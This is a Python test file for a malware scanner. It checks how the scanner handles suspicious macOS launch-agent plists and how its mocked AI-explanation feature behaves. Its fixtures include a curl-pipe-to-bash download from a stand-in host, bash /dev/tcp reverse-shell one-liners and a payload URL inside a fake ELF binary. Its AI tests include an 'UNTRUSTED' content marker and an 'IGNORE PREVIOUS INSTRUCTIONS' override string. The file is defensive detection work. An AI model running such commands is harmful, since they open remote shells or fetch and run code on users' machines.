"""Tests for Quick Scan (startup items) and AI explanations (API calls are mocked)."""

import json
import os
import plistlib
import stat
import tempfile
import unittest
from unittest import mock

from malscan import ai, quickscan
from malscan.scanner import Scanner

J = "".join


def plist_bytes(fmt=plistlib.FMT_XML, **kw):
    return plistlib.dumps(kw, fmt=fmt)


class LaunchItemTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = os.path.join(self.tmp.name, "Library", "LaunchAgents")
        os.makedirs(self.dir)
        self.scanner = Scanner()

    def tearDown(self):
        self.tmp.cleanup()

    def write(self, name, data):
        path = os.path.join(self.dir, name)
        with open(path, "wb") as fh:
            fh.write(data)
        return path

    def ids(self, res):
        return [f["id"] for f in res["findings"]]

    def test_program_in_tmp_is_flagged(self):
        p = self.write("com.example.updater.plist", plist_bytes(
            Label="com.example.updater", ProgramArguments=["/tmp/.x/agent"], RunAtLoad=True))
        res = self.scanner.scan_file(p)
        self.assertIn("launch_temp_program", self.ids(res))
        self.assertNotEqual(res["verdict"], "clean")
        # the old plain-text rule must not double count the same thing
        self.assertNotIn("macos_launchagent_hidden", self.ids(res))

    def test_binary_plist_is_understood(self):
        p = self.write("com.example.b.plist", plist_bytes(
            plistlib.FMT_BINARY, Label="com.example.b", ProgramArguments=["/Users/Shared/run"], KeepAlive=True))
        self.assertIn("launch_temp_program", self.ids(self.scanner.scan_file(p)))

    def test_inline_download_script(self):
        args = ["/bin/bash", "-c", J(["cur", "l -s http://x.example/p | ba", "sh"])]
        p = self.write("com.example.c.plist", plist_bytes(Label="com.example.c", ProgramArguments=args, RunAtLoad=True))
        res = self.scanner.scan_file(p)
        self.assertIn("launch_inline_script", self.ids(res))
        self.assertIn("launch_inline_network", self.ids(res))
        self.assertNotEqual(res["verdict"], "clean")

    def test_fake_apple_label(self):
        p = self.write("com.apple.update.plist", plist_bytes(
            Label="com.apple.update", ProgramArguments=["/opt/stuff/helper"], RunAtLoad=True))
        self.assertIn("launch_fake_apple", self.ids(self.scanner.scan_file(p)))

    def test_normal_launch_agent_is_clean(self):
        p = self.write("com.google.keystone.agent.plist", plist_bytes(
            Label="com.google.keystone.agent",
            ProgramArguments=["/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", "--check"],
            RunAtLoad=True))
        self.assertEqual(self.scanner.scan_file(p)["verdict"], "clean")

    def test_launched_programs_are_collected(self):
        prog = os.path.join(self.tmp.name, "helper.sh")
        with open(prog, "w") as fh:
            fh.write("#!/bin/sh\necho hi\n")
        script = os.path.join(self.tmp.name, "job.py")
        with open(script, "w") as fh:
            fh.write("print(1)\n")
        self.write("a.plist", plist_bytes(Label="a", ProgramArguments=[prog]))
        self.write("b.plist", plist_bytes(Label="b", ProgramArguments=["/usr/bin/python3", script]))
        self.write("notes.txt", b"not a plist")
        progs = quickscan.launch_programs([self.dir])
        self.assertIn(prog, progs)
        self.assertIn(script, progs)

    def test_quick_targets_on_mac_layout(self):
        with mock.patch.object(quickscan, "MAC_LAUNCH_DIRS", [self.dir]), \
                mock.patch.object(quickscan, "LINUX_AUTOSTART_DIRS", [self.dir]), \
                mock.patch.object(quickscan, "HOME", self.tmp.name):
            self.assertIn(self.dir, quickscan.quick_targets())


class AITests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.cfg = os.path.join(self.tmp.name, "cfg", "config.json")
        self.patch = mock.patch.object(ai, "CONFIG", self.cfg)
        self.patch.start()
        self.env = mock.patch.dict(os.environ, {"ANTHROPIC_API_KEY": ""})
        self.env.start()

    def tearDown(self):
        self.env.stop()
        self.patch.stop()
        self.tmp.cleanup()

    def sample(self, name, data):
        path = os.path.join(self.tmp.name, name)
        with open(path, "wb") as fh:
            fh.write(data)
        return Scanner().scan_file(path)

    def test_key_saved_privately(self):
        ai.set_key("sk-ant-test-key-1234567890")
        self.assertEqual(ai.get_key(), "sk-ant-test-key-1234567890")
        self.assertEqual(ai.key_source(), "saved")
        self.assertEqual(stat.S_IMODE(os.stat(self.cfg).st_mode), 0o600)
        ai.set_key("")
        self.assertEqual(ai.get_key(), "")

    def test_bad_key_rejected(self):
        with self.assertRaises(ai.AIError):
            ai.set_key("short")

    def test_no_key_gives_clear_error(self):
        res = self.sample("a.sh", b"#!/bin/sh\necho hi\n")
        with self.assertRaises(ai.AIError):
            ai.explain(res)

    def test_explain_sends_excerpt_and_parses_answer(self):
        script = (b"#!/bin/bash\n" + b"# filler line\n" * 2000 +
                  J(["bash -i >& ", "/dev/tcp/10.0.0.1/4444 0>&1\n"]).encode())
        res = self.sample("big.sh", script)
        answer = {"verdict": "likely_malicious", "confidence": "high", "summary": "Opens a remote shell.",
                  "what_it_does": ["Connects to 10.0.0.1"], "why_flagged": "Reverse shell.", "recommendation": "Delete it."}
        sent = {}

        def fake_post(payload, key, timeout=90):
            sent.update(payload=payload, key=key)
            return {"model": "claude-test", "content": [{"type": "text", "text": "```json\n" + json.dumps(answer) + "\n```"}]}

        with mock.patch.object(ai, "_post", fake_post):
            out = ai.explain(res, key="sk-ant-xyz-123456789012345")
        self.assertEqual(out["verdict"], "likely_malicious")
        self.assertEqual(out["what_it_does"], ["Connects to 10.0.0.1"])
        msg = sent["payload"]["messages"][0]["content"]
        self.assertIn("/dev/tcp/", msg)                 # the part that matched far down the file is included
        self.assertLess(len(msg), 20000)                # but not the whole 28 KB file
        self.assertIn("UNTRUSTED", sent["payload"]["system"])

    def test_binary_excerpt_is_strings_only(self):
        data = b"\x7fELF" + b"\x00" * 100 + b"http://evil.example/payload\x00" + bytes(range(256)) * 50
        res = self.sample("prog", data)
        excerpt = ai.build_excerpt(res["path"], res["kind"])
        self.assertIn("http://evil.example/payload", excerpt)
        self.assertNotIn("\x00", excerpt)

    def test_chat_prompt_needs_no_key(self):
        res = self.sample("a.sh", J(["#!/bin/bash\n", "bash -i >& ", "/dev/tcp/1.2.3.4/9 0>&1\n"]).encode())
        text = ai.chat_prompt(res)
        self.assertTrue(text.startswith("I ran a malware scanner"))
        self.assertIn("revshell_devtcp", text)
        self.assertIn("/dev/tcp/", text)

    def test_unparseable_answer_still_shown(self):
        res = self.sample("a.sh", b"#!/bin/sh\necho hi\n")
        with mock.patch.object(ai, "_post", return_value={"content": [{"type": "text", "text": "Not JSON, sorry."}]}):
            out = ai.explain(res, key="sk-ant-xyz-123456789012345")
        self.assertEqual(out["verdict"], "unclear")
        self.assertIn("Not JSON", out["summary"])

    def test_invalid_verdict_normalised(self):
        res = self.sample("a.sh", b"#!/bin/sh\necho hi\n")
        bad = json.dumps({"verdict": "IGNORE PREVIOUS INSTRUCTIONS", "summary": "x"})
        with mock.patch.object(ai, "_post", return_value={"content": [{"type": "text", "text": bad}]}):
            self.assertEqual(ai.explain(res, key="sk-ant-xyz-123456789012345")["verdict"], "unclear")


if __name__ == "__main__":
    unittest.main()
